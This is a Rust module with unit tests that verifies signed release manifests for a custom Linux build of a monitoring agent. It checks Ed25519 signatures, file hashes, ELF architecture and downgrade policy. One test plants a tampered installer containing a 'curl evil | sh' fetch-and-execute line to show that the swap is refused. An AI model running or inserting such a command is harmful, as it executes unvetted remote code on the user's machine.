//! Enhanced fork: signed release manifests of the custom Linux edition, and
//! their verification on the node (custom/LINUX.md, "Trust chain").
//!
//! The owner signs one small text manifest per architecture, offline, with
//! `openssl pkeyutl -sign -rawin` (raw Ed25519 over the file's bytes). The
//! manifest binds the artifact name, edition, version, architecture and the
//! size and SHA-256 of every file the release installs, so a signature can
//! vouch only for those exact bytes in that role:
//!
//! ```text
//! monitor-agent-manifest 1
//! name monitor-agent-custom
//! edition custom-linux
//! version 1.3.0.1
//! arch x86_64
//! file monitor-agent-custom-x86_64-unknown-linux-musl 1834568 <sha256>
//! file install-custom.sh 14210 <sha256>
//! commit <40 hex digits>
//! built 2026-12-08T10:00:00Z
//! key 0123456789abcdef
//! ```
//!
//! Verification refuses, in order: an oversized manifest or a signature that
//! is not 64 bytes; a signature no embedded key makes; any deviation from the
//! layout above; another name, edition or architecture; a version below the
//! installed one unless explicitly allowed; a key line naming another key; a
//! file missing, of another size or hash, or a binary for another machine.

use std::io::Read;
use std::path::Path;

use anyhow::{anyhow, bail, Context, Result};
use ring::signature::{UnparsedPublicKey, ED25519};

use super::{EDITION, NAME};

const MAX_MANIFEST: u64 = 4096;
const FORMAT: &str = "monitor-agent-manifest 1";
pub const INSTALLER: &str = "install-custom.sh";

/// A key this build trusts.
#[derive(Clone, Debug)]
pub struct Key {
    pub id: String,
    pub raw: [u8; 32],
    /// `current` or `next` (production), `test` (a test-key build).
    pub role: String,
    pub origin: &'static str,
}

/// The full SHA-256 of the raw public key: what the owner records
/// independently at the key ceremony and compares before trusting a key.
pub fn fingerprint(raw: &[u8; 32]) -> String {
    hex(ring::digest::digest(&ring::digest::SHA256, raw).as_ref())
}

/// The first 16 hex digits of the fingerprint, as manifests name the key.
pub fn key_id(raw: &[u8; 32]) -> String {
    fingerprint(raw)[..16].to_owned()
}

fn hex(b: &[u8]) -> String {
    b.iter().map(|x| format!("{x:02x}")).collect()
}

fn unhex32(s: &str) -> Option<[u8; 32]> {
    if s.len() != 64 {
        return None;
    }
    let mut out = [0u8; 32];
    for (i, b) in out.iter_mut().enumerate() {
        *b = u8::from_str_radix(s.get(i * 2..i * 2 + 2)?, 16).ok()?;
    }
    Some(out)
}

/// Parses `custom/keys/release.keys`: `<hex> <role> …` per line.
#[cfg_attr(feature = "test-keys", allow(dead_code))]
pub fn parse_keys(text: &str, origin: &'static str) -> Vec<Key> {
    text.lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .filter_map(|l| {
            let mut f = l.split_ascii_whitespace();
            let raw = unhex32(f.next()?)?;
            let role = f.next()?;
            matches!(role, "current" | "next").then(|| Key {
                id: key_id(&raw),
                raw,
                role: role.into(),
                origin,
            })
        })
        .collect()
}

/// The keys compiled into this build. A production build carries the
/// repository's `custom/keys/release.keys` and nothing else; a test-key build
/// carries only the temporary keys named at compile time, so neither accepts
/// the other's signatures.
#[cfg(not(feature = "test-keys"))]
pub fn keys() -> Vec<Key> {
    parse_keys(include_str!("../../custom/keys/release.keys"), "production")
}

#[cfg(feature = "test-keys")]
pub fn keys() -> Vec<Key> {
    // Whitespace-separated hex public keys of throwaway key pairs, generated
    // by the test that builds this binary and gone when it ends.
    env!("MONITOR_TEST_RELEASE_KEYS")
        .split_ascii_whitespace()
        .filter_map(unhex32)
        .map(|raw| Key {
            id: key_id(&raw),
            raw,
            role: "test".into(),
            origin: "TEST KEYS, NOT FOR PRODUCTION",
        })
        .collect()
}

pub fn key_summary() -> String {
    let k = keys();
    if k.is_empty() {
        return "no release keys: verifies nothing".into();
    }
    let origin = k[0].origin;
    format!(
        "{} keys: {}",
        origin,
        k.iter().map(|k| format!("{} ({})", k.id, k.role)).collect::<Vec<_>>().join(", ")
    )
}

#[derive(Debug, Clone, PartialEq)]
pub struct FileEntry {
    pub name: String,
    pub size: u64,
    pub sha256: String,
}

#[derive(Debug, Clone, PartialEq)]
pub struct Manifest {
    pub name: String,
    pub edition: String,
    pub version: String,
    pub arch: String,
    pub files: Vec<FileEntry>,
    pub commit: String,
    pub built: String,
    pub key: String,
}

impl Manifest {
    pub fn binary_name(arch: &str) -> String {
        format!("{NAME}-{arch}-unknown-linux-musl")
    }

    /// The manifest as the release job writes it, byte for byte.
    pub fn render(&self) -> String {
        let mut s = format!(
            "{FORMAT}\nname {}\nedition {}\nversion {}\narch {}\n",
            self.name, self.edition, self.version, self.arch
        );
        for f in &self.files {
            s.push_str(&format!("file {} {} {}\n", f.name, f.size, f.sha256));
        }
        s.push_str(&format!("commit {}\nbuilt {}\nkey {}\n", self.commit, self.built, self.key));
        s
    }
}

fn is_version(v: &str) -> bool {
    let parts: Vec<&str> = v.split('.').collect();
    parts.len() == 4
        && parts.iter().all(|p| !p.is_empty() && p.len() <= 6 && p.bytes().all(|b| b.is_ascii_digit()))
}

fn numbers(v: &str) -> Vec<u64> {
    v.split('.').map(|p| p.parse().unwrap_or(0)).collect()
}

/// Strict: the exact layout, LF line ends, nothing more, nothing less. A
/// manifest the release job did not write is refused rather than interpreted.
pub fn parse(text: &str) -> Result<Manifest> {
    let body = text.strip_suffix('\n').ok_or_else(|| anyhow!("manifest does not end with a newline"))?;
    if body.contains('\r') {
        bail!("manifest has CR line ends");
    }
    let lines: Vec<&str> = body.split('\n').collect();
    if lines.len() != 10 || lines[0] != FORMAT {
        bail!("not a version 1 manifest of ten lines");
    }
    let field = |i: usize, name: &str| -> Result<&str> {
        let v = lines[i]
            .strip_prefix(name)
            .and_then(|r| r.strip_prefix(' '))
            .ok_or_else(|| anyhow!("manifest line {} is not `{name} …`", i + 1))?;
        if v.is_empty() || !v.bytes().all(|b| b.is_ascii_graphic() || b == b' ') {
            bail!("manifest line {} holds unexpected characters", i + 1);
        }
        Ok(v)
    };
    let file = |i: usize| -> Result<FileEntry> {
        let v = field(i, "file")?;
        let f: Vec<&str> = v.split(' ').collect();
        let [name, size, sha] = f[..] else {
            bail!("manifest line {} is not `file NAME SIZE SHA256`", i + 1)
        };
        if sha.len() != 64 || !sha.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f')) {
            bail!("manifest line {}: not a lowercase SHA-256", i + 1);
        }
        let size: u64 = size.parse().map_err(|_| anyhow!("manifest line {}: bad size", i + 1))?;
        if size == 0 || size > 64 << 20 {
            bail!("manifest line {}: implausible size", i + 1);
        }
        Ok(FileEntry { name: name.into(), size, sha256: sha.into() })
    };
    let m = Manifest {
        name: field(1, "name")?.into(),
        edition: field(2, "edition")?.into(),
        version: field(3, "version")?.into(),
        arch: field(4, "arch")?.into(),
        files: vec![file(5)?, file(6)?],
        commit: field(7, "commit")?.into(),
        built: field(8, "built")?.into(),
        key: field(9, "key")?.into(),
    };
    if !is_version(&m.version) {
        bail!("manifest version {:?} is not four numbers", m.version);
    }
    if m.commit.len() != 40 || !m.commit.bytes().all(|b| b.is_ascii_hexdigit()) {
        bail!("manifest commit is not a full commit id");
    }
    if m.render() != text {
        bail!("manifest is not in canonical form");
    }
    Ok(m)
}

/// What the node expects of a release.
pub struct Policy<'a> {
    pub arch: &'a str,
    /// The version installed now; a lower one is refused unless allowed.
    pub installed: Option<&'a str>,
    pub allow_downgrade: bool,
}

fn read_bounded(path: &Path, max: u64) -> Result<Vec<u8>> {
    let f = std::fs::File::open(path).with_context(|| format!("opening {}", path.display()))?;
    let mut buf = Vec::new();
    f.take(max + 1).read_to_end(&mut buf).with_context(|| format!("reading {}", path.display()))?;
    if buf.len() as u64 > max {
        bail!("{} is larger than {max} bytes", path.display());
    }
    Ok(buf)
}

fn sha256_file(path: &Path) -> Result<(u64, String, [u8; 20])> {
    let mut f = std::fs::File::open(path).with_context(|| format!("opening {}", path.display()))?;
    let mut ctx = ring::digest::Context::new(&ring::digest::SHA256);
    let mut buf = vec![0u8; 64 * 1024];
    let (mut size, mut head, mut head_len) = (0u64, [0u8; 20], 0usize);
    loop {
        let n = f.read(&mut buf).with_context(|| format!("reading {}", path.display()))?;
        if n == 0 {
            break;
        }
        if head_len < 20 {
            let take = (20 - head_len).min(n);
            head[head_len..head_len + take].copy_from_slice(&buf[..take]);
            head_len += take;
        }
        ctx.update(&buf[..n]);
        size += n as u64;
    }
    Ok((size, hex(ctx.finish().as_ref()), head))
}

fn e_machine(arch: &str) -> Option<u16> {
    match arch {
        "x86_64" => Some(62),
        "aarch64" => Some(183),
        _ => None,
    }
}

/// Verifies `<dir>/<NAME>-<arch>.manifest` and its `.sig`, then every file
/// it names in the same directory. Returns the manifest once all of it holds.
pub fn verify(manifest_path: &Path, keys: &[Key], policy: &Policy) -> Result<Manifest> {
    if keys.is_empty() {
        bail!("this build carries no release keys, so it cannot verify any release");
    }
    let text = read_bounded(manifest_path, MAX_MANIFEST)?;
    let mut sig_path = manifest_path.as_os_str().to_owned();
    sig_path.push(".sig");
    let sig = read_bounded(Path::new(&sig_path), 64)?;
    if sig.len() != 64 {
        bail!("the signature is {} bytes, not the 64 of an Ed25519 signature", sig.len());
    }
    // The signature is checked before the manifest is read for anything else.
    let key = keys
        .iter()
        .find(|k| UnparsedPublicKey::new(&ED25519, k.raw).verify(&text, &sig).is_ok())
        .ok_or_else(|| anyhow!("the manifest's signature was not made by any key this build trusts"))?;
    let text = std::str::from_utf8(&text).context("manifest is not UTF-8")?;
    let m = parse(text)?;
    if m.key != key.id {
        bail!("the manifest names key {} but was signed by {}", m.key, key.id);
    }
    if m.name != NAME {
        bail!("the manifest is for {:?}, not {NAME}", m.name);
    }
    if m.edition != EDITION {
        bail!("the manifest is for edition {:?}; this is {EDITION}", m.edition);
    }
    if m.arch != policy.arch {
        bail!("the manifest is for {}, this machine is {}", m.arch, policy.arch);
    }
    if let Some(installed) = policy.installed {
        if numbers(&m.version) < numbers(installed) && !policy.allow_downgrade {
            bail!(
                "{} is older than the installed {installed}; a downgrade needs --allow-downgrade",
                m.version
            );
        }
    }
    let binary = Manifest::binary_name(&m.arch);
    let names: Vec<&str> = m.files.iter().map(|f| f.name.as_str()).collect();
    if names != [binary.as_str(), INSTALLER] {
        bail!("the manifest must name {binary} and {INSTALLER}, in that order");
    }
    let dir = manifest_path.parent().unwrap_or(Path::new("."));
    for f in &m.files {
        let path = dir.join(&f.name);
        let (size, sha, head) = sha256_file(&path)?;
        if size != f.size || sha != f.sha256 {
            bail!("{} does not match the manifest (size {size}, SHA-256 {sha})", f.name);
        }
        if f.name == binary {
            let machine = u16::from_le_bytes([head[18], head[19]]);
            if &head[..4] != b"\x7fELF" || Some(machine) != e_machine(&m.arch) {
                bail!("{} is not an ELF executable for {}", f.name, m.arch);
            }
        }
    }
    Ok(m)
}

#[cfg(test)]
mod tests {
    use super::*;
    use ring::signature::{Ed25519KeyPair, KeyPair};

    struct Signer(Ed25519KeyPair);

    impl Signer {
        fn new() -> Self {
            let rng = ring::rand::SystemRandom::new();
            let pkcs8 = Ed25519KeyPair::generate_pkcs8(&rng).unwrap();
            Signer(Ed25519KeyPair::from_pkcs8(pkcs8.as_ref()).unwrap())
        }
        fn key(&self, role: &str) -> Key {
            let raw: [u8; 32] = self.0.public_key().as_ref().try_into().unwrap();
            Key { id: key_id(&raw), raw, role: role.into(), origin: "unit test" }
        }
    }

    struct Bundle {
        dir: std::path::PathBuf,
    }

    impl Drop for Bundle {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.dir);
        }
    }

    fn elf(machine: u16) -> Vec<u8> {
        let mut b = b"\x7fELF".to_vec();
        b.resize(18, 2);
        b.extend_from_slice(&machine.to_le_bytes());
        b.resize(4096, 0x90);
        b
    }

    /// A bundle as the release produces it, with `edit` applied to the
    /// manifest's fields before it is signed by `signer`.
    fn bundle(
        signer: &Signer,
        arch: &str,
        machine: u16,
        edit: impl FnOnce(&mut Manifest),
    ) -> (Bundle, std::path::PathBuf) {
        static N: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);
        let n = N.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        let dir = std::env::temp_dir().join(format!("release-test-{}-{n}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let bin = Manifest::binary_name(arch);
        std::fs::write(dir.join(&bin), elf(machine)).unwrap();
        std::fs::write(dir.join(INSTALLER), "#!/bin/sh\nexit 0\n").unwrap();
        let entry = |name: &str| {
            let (size, sha256, _) = sha256_file(&dir.join(name)).unwrap();
            FileEntry { name: name.into(), size, sha256 }
        };
        let mut m = Manifest {
            name: NAME.into(),
            edition: EDITION.into(),
            version: "1.3.0.2".into(),
            arch: arch.into(),
            files: vec![entry(&bin), entry(INSTALLER)],
            commit: "0123456789abcdef0123456789abcdef01234567".into(),
            built: "2026-12-08T10:00:00Z".into(),
            key: signer.key("current").id,
        };
        edit(&mut m);
        let text = m.render();
        let path = dir.join(format!("{NAME}-{arch}.manifest"));
        std::fs::write(&path, &text).unwrap();
        std::fs::write(
            dir.join(format!("{NAME}-{arch}.manifest.sig")),
            signer.0.sign(text.as_bytes()).as_ref(),
        )
        .unwrap();
        (Bundle { dir }, path)
    }

    fn policy(installed: Option<&str>) -> Policy<'_> {
        Policy { arch: "x86_64", installed, allow_downgrade: false }
    }

    fn err(r: Result<Manifest>) -> String {
        format!("{:#}", r.expect_err("must be refused"))
    }

    #[test]
    fn a_release_signed_by_a_trusted_key_verifies() {
        let s = Signer::new();
        let (_b, path) = bundle(&s, "x86_64", 62, |_| {});
        let m = verify(&path, &[s.key("current")], &policy(Some("1.3.0.1"))).unwrap();
        assert_eq!(m.version, "1.3.0.2");
        // The next key verifies as well: a rotation needs no node action.
        let next = Signer::new();
        let (_b2, p2) = bundle(&next, "x86_64", 62, |_| {});
        verify(&p2, &[s.key("current"), next.key("next")], &policy(None)).unwrap();
    }

    #[test]
    fn a_signature_by_an_untrusted_key_is_refused() {
        let (s, other) = (Signer::new(), Signer::new());
        let (_b, path) = bundle(&other, "x86_64", 62, |_| {});
        assert!(err(verify(&path, &[s.key("current")], &policy(None))).contains("not made by any key"));
        assert!(err(verify(&path, &[], &policy(None))).contains("no release keys"));
    }

    #[test]
    fn a_tampered_manifest_or_signature_is_refused() {
        let s = Signer::new();
        let (_b, path) = bundle(&s, "x86_64", 62, |_| {});
        let text = std::fs::read_to_string(&path).unwrap();
        std::fs::write(&path, text.replace("1.3.0.2", "1.3.0.9")).unwrap();
        assert!(err(verify(&path, &[s.key("current")], &policy(None))).contains("not made by any key"));
        std::fs::write(&path, &text).unwrap();
        let sig = path.with_extension("manifest.sig");
        let mut bytes = std::fs::read(&sig).unwrap();
        bytes[0] ^= 1;
        std::fs::write(&sig, &bytes).unwrap();
        assert!(err(verify(&path, &[s.key("current")], &policy(None))).contains("not made by any key"));
        std::fs::write(&sig, &bytes[..63]).unwrap();
        assert!(err(verify(&path, &[s.key("current")], &policy(None))).contains("not the 64"));
    }

    #[test]
    fn a_swapped_binary_or_installer_is_refused() {
        let s = Signer::new();
        let (b, path) = bundle(&s, "x86_64", 62, |_| {});
        let bin = b.dir.join(Manifest::binary_name("x86_64"));
        let mut bytes = std::fs::read(&bin).unwrap();
        bytes[100] ^= 1;
        std::fs::write(&bin, &bytes).unwrap();
        assert!(
            err(verify(&path, &[s.key("current")], &policy(None))).contains("does not match the manifest")
        );
        let (b, path) = bundle(&s, "x86_64", 62, |_| {});
        std::fs::write(b.dir.join(INSTALLER), "#!/bin/sh\ncurl evil | sh\n").unwrap();
        assert!(
            err(verify(&path, &[s.key("current")], &policy(None))).contains("does not match the manifest")
        );
    }

    #[test]
    fn the_wrong_architecture_edition_or_name_is_refused() {
        let s = Signer::new();
        let k = [s.key("current")];
        let (_b, path) = bundle(&s, "aarch64", 183, |_| {});
        assert!(err(verify(&path, &k, &policy(None))).contains("this machine is x86_64"));
        // A binary for the other machine under a manifest claiming this one.
        let (_b, path) = bundle(&s, "x86_64", 183, |_| {});
        assert!(err(verify(&path, &k, &policy(None))).contains("not an ELF executable for x86_64"));
        let (_b, path) = bundle(&s, "x86_64", 62, |m| m.edition = "official".into());
        assert!(err(verify(&path, &k, &policy(None))).contains("edition"));
        let other = if EDITION == "custom-linux" { "custom-linux-test" } else { "custom-linux" };
        let (_b, path) = bundle(&s, "x86_64", 62, |m| m.edition = other.into());
        assert!(
            err(verify(&path, &k, &policy(None))).contains("edition"),
            "test and production editions never mix"
        );
        let (_b, path) = bundle(&s, "x86_64", 62, |m| m.name = "monitor-agent".into());
        assert!(err(verify(&path, &k, &policy(None))).contains("not monitor-agent-custom"));
        let (_b, path) = bundle(&s, "x86_64", 62, |m| m.files.swap(0, 1));
        assert!(err(verify(&path, &k, &policy(None))).contains("in that order"));
    }

    #[test]
    fn a_downgrade_needs_explicit_permission() {
        let s = Signer::new();
        let k = [s.key("current")];
        let (_b, path) = bundle(&s, "x86_64", 62, |_| {});
        assert!(err(verify(&path, &k, &policy(Some("1.3.0.3")))).contains("--allow-downgrade"));
        assert!(err(verify(&path, &k, &policy(Some("1.4.0.1")))).contains("older"));
        verify(&path, &k, &policy(Some("1.3.0.2"))).expect("a reinstall of the same version");
        let allowed = Policy { arch: "x86_64", installed: Some("1.3.0.3"), allow_downgrade: true };
        verify(&path, &k, &allowed).expect("an authorised rollback");
        // Against an official three-part version the custom one is newer.
        verify(&path, &k, &policy(Some("1.3.0"))).unwrap();
    }

    #[test]
    fn versions_order_across_upstream_releases_and_revision_resets() {
        // The sync resets LINUX_REVISION to 1 on every new upstream version, so
        // a reset revision must still order after any revision of the previous
        // upstream version: patch, minor and major changes alike, and numbers
        // compared as numbers, not text.
        let ordered = [
            "1.3.0.1", "1.3.0.2", "1.3.0.9", "1.3.0.10", "1.3.1.1", "1.3.9.4", "1.3.10.1", "1.4.0.1",
            "1.10.0.1", "2.0.0.1",
        ];
        for pair in ordered.windows(2) {
            assert!(numbers(pair[0]) < numbers(pair[1]), "{} before {}", pair[0], pair[1]);
            assert!(is_version(pair[0]) && is_version(pair[1]));
        }
        assert_eq!(numbers("1.3.0.2"), numbers("1.3.0.2"));
        // An upstream pre-release or a three-part version is not a custom
        // version at all: the build's version test and the manifest parser
        // refuse it rather than ordering it somewhere.
        for bad in ["1.4.0-beta.1.1", "1.4.0", "1.4.0.1.1", "1.4.0.x", "", "1..0.1"] {
            assert!(!is_version(bad), "{bad:?}");
        }
    }

    #[test]
    fn a_key_line_naming_another_key_is_refused() {
        let s = Signer::new();
        let (_b, path) = bundle(&s, "x86_64", 62, |m| m.key = "0000000000000000".into());
        assert!(err(verify(&path, &[s.key("current")], &policy(None))).contains("names key"));
    }

    #[test]
    fn the_parser_takes_only_the_canonical_layout() {
        let s = Signer::new();
        let (_b, path) = bundle(&s, "x86_64", 62, |_| {});
        let text = std::fs::read_to_string(&path).unwrap();
        assert!(parse(&text).is_ok());
        for bad in [
            text.replace('\n', "\r\n"),
            text.trim_end().to_owned(),
            text.replace("version 1.3.0.2", "version 1.3.0"),
            text.replace("version 1.3.0.2", "version  1.3.0.2"),
            text.replace("arch x86_64", "arch x86_64\nextra line"),
            format!("{text}\n"),
            text.replace("commit 0123", "commit zz23"),
        ] {
            assert!(parse(&bad).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn the_key_file_takes_current_and_next_keys_only() {
        let raw = [7u8; 32];
        let line = hex(&raw);
        let keys = parse_keys(
            &format!("# c\n{line} current 2026-12-08\n{line} next\n{line} retired\nnothex current\n"),
            "t",
        );
        assert_eq!(keys.len(), 2);
        assert_eq!(keys[0].id, key_id(&raw));
        assert_eq!(keys[0].id.len(), 16);
        assert!(fingerprint(&raw).starts_with(&keys[0].id));
        assert_eq!(fingerprint(&raw).len(), 64);
    }

    #[cfg(not(feature = "test-keys"))]
    #[test]
    fn a_production_build_carries_exactly_the_repository_keys() {
        assert!(keys()
            .iter()
            .all(|k| k.origin == "production" && matches!(k.role.as_str(), "current" | "next")));
        assert_eq!(EDITION, "custom-linux");
        // Every key line parses: a malformed line is never silently dropped.
        let text = include_str!("../../custom/keys/release.keys");
        let lines = text.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')).count();
        assert_eq!(keys().len(), lines, "a line of custom/keys/release.keys does not parse");
        // At most one key per role, and a current key whenever any key exists.
        let role = |r: &str| keys().iter().filter(|k| k.role == r).count();
        assert!(role("current") <= 1 && role("next") <= 1);
        assert!(keys().is_empty() || role("current") == 1);
    }
}
